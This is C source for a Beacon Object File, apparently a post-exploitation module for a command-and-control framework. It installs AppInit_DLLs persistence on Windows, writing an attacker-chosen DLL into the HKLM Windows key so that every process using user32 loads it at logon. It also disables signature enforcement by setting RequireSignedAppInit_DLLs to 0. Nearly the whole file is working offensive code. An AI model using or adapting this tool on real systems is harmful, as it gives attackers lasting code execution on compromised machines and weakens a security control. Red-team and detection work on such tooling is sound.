/*
 * bof-appinit <dll> [remove]
 *
 * AppInit_DLLs persistence:
 *   HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows
 *     AppInit_DLLs            REG_SZ  (semicolon separated)
 *     LoadAppInit_DLLs        REG_DWORD 1
 *     RequireSignedAppInit_DLLs REG_DWORD 0
 *
 * Every user32.dll consumer loads the listed DLLs at logon, so the payload
 * runs inside interactive processes.  Requires local admin and a logoff or
 * reboot to take effect.
 *
 * remove=1 removes the DLL from the list; the DLL list may then be empty.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#define APPINITPATH "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows"

static int ci_equals(const char *a, const char *b)
{
    return bof_stricmp(a, b) == 0;
}

/* Remove one DLL from a semicolon-separated list. */
static void list_remove(const char *list, const char *dll, char *out, int outsz)
{
    const char *p = list;
    int o = 0;

    out[0] = 0;
    while (*p) {
        const char *e = bof_strchr(p, ';');
        int n = e ? (int)(e - p) : (int)bof_strlen(p);
        char one[512];
        int i;
        if (n >= (int)sizeof(one)) n = sizeof(one) - 1;
        for (i = 0; i < n; i++) one[i] = p[i];
        one[n] = 0;
        bof_trim(one);
        if (one[0] && !ci_equals(one, dll)) {
            if (o && o < outsz - 1) out[o++] = ';';
            {
                int j = 0;
                while (one[j] && o < outsz - 1) out[o++] = one[j++];
            }
        }
        if (!e) break;
        p = e + 1;
    }
    out[o] = 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *dll = NULL;
    int dlen = 0, remove = 0;
    HKEY h;
    LONG rc;
    char current[4096], updated[4096];
    DWORD len = sizeof(current), type = 0;
    DWORD one = 1, zero = 0;

    BeaconDataParse(&parser, args, alen);
    dll = BeaconDataExtract(&parser, &dlen);
    remove = BeaconDataInt(&parser);

    BeaconPrintf(CALLBACK_OUTPUT, "================ AppInit_DLLs ================\n");

    if (!dll || !dll[0]) {
        bof_error_text("AppInit", "a DLL path (or remove=1 with the DLL to drop) is required");
        return;
    }

    rc = ADVAPI32$RegCreateKeyExA(HKEY_LOCAL_MACHINE, APPINITPATH, 0, NULL,
                                  REG_OPTION_NON_VOLATILE,
                                  KEY_QUERY_VALUE | KEY_SET_VALUE, NULL,
                                  &h, NULL);
    if (rc != ERROR_SUCCESS) {
        bof_error_win32("RegCreateKeyEx(AppInit)", rc,
                        "administrator rights are required");
        return;
    }

    current[0] = 0;
    len = sizeof(current);
    if (ADVAPI32$RegQueryValueExA(h, "AppInit_DLLs", NULL, &type,
                                  (LPBYTE)current, &len) != ERROR_SUCCESS ||
        type != REG_SZ)
        current[0] = 0;

    if (remove) {
        list_remove(current, dll, updated, sizeof(updated));
        if (bof_strcmp(updated, current) == 0) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] '%s' was not present in AppInit_DLLs\n", dll);
        } else {
            rc = ADVAPI32$RegSetValueExA(h, "AppInit_DLLs", 0, REG_SZ,
                                         (const BYTE *)updated,
                                         (DWORD)bof_strlen(updated) + 1);
            if (rc == ERROR_SUCCESS)
                BeaconPrintf(CALLBACK_OUTPUT,
                             "[+] removed '%s' from AppInit_DLLs\n", dll);
            else
                bof_error_win32("RegSetValueEx(AppInit_DLLs)", rc,
                                "the list could not be updated");
        }
    } else {
        int already = 0;
        const char *p = current;
        while (*p) {
            const char *e = bof_strchr(p, ';');
            int n = e ? (int)(e - p) : (int)bof_strlen(p);
            char one[512];
            int i;
            if (n >= (int)sizeof(one)) n = sizeof(one) - 1;
            for (i = 0; i < n; i++) one[i] = p[i];
            one[n] = 0;
            bof_trim(one);
            if (ci_equals(one, dll)) already = 1;
            if (!e) break;
            p = e + 1;
        }

        if (already) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] '%s' is already listed\n", dll);
        } else {
            bof_strncpy(updated, current, sizeof(updated));
            if (updated[0])
                bof_strncat(updated, ";", sizeof(updated) - bof_strlen(updated) - 1);
            bof_strncat(updated, dll, sizeof(updated) - bof_strlen(updated) - 1);
            rc = ADVAPI32$RegSetValueExA(h, "AppInit_DLLs", 0, REG_SZ,
                                         (const BYTE *)updated,
                                         (DWORD)bof_strlen(updated) + 1);
            if (rc != ERROR_SUCCESS) {
                bof_error_win32("RegSetValueEx(AppInit_DLLs)", rc,
                                "the DLL list could not be written");
                ADVAPI32$RegCloseKey(h);
                return;
            }
            BeaconPrintf(CALLBACK_OUTPUT, "[+] AppInit_DLLs = %s\n", updated);
        }

        rc = ADVAPI32$RegSetValueExA(h, "LoadAppInit_DLLs", 0, REG_DWORD,
                                     (const BYTE *)&one, sizeof(one));
        if (rc != ERROR_SUCCESS)
            bof_error_win32("RegSetValueEx(LoadAppInit_DLLs)", rc,
                            "the loader switch could not be set");
        rc = ADVAPI32$RegSetValueExA(h, "RequireSignedAppInit_DLLs", 0,
                                     REG_DWORD, (const BYTE *)&zero, sizeof(zero));
        if (rc != ERROR_SUCCESS)
            bof_error_win32("RegSetValueEx(RequireSignedAppInit_DLLs)", rc,
                            "signature enforcement could not be disabled");
        if (rc == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] LoadAppInit_DLLs=1, RequireSignedAppInit_DLLs=0\n");
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] takes effect at the next interactive logon for all user32 processes\n");
        }
    }

    ADVAPI32$RegCloseKey(h);
}
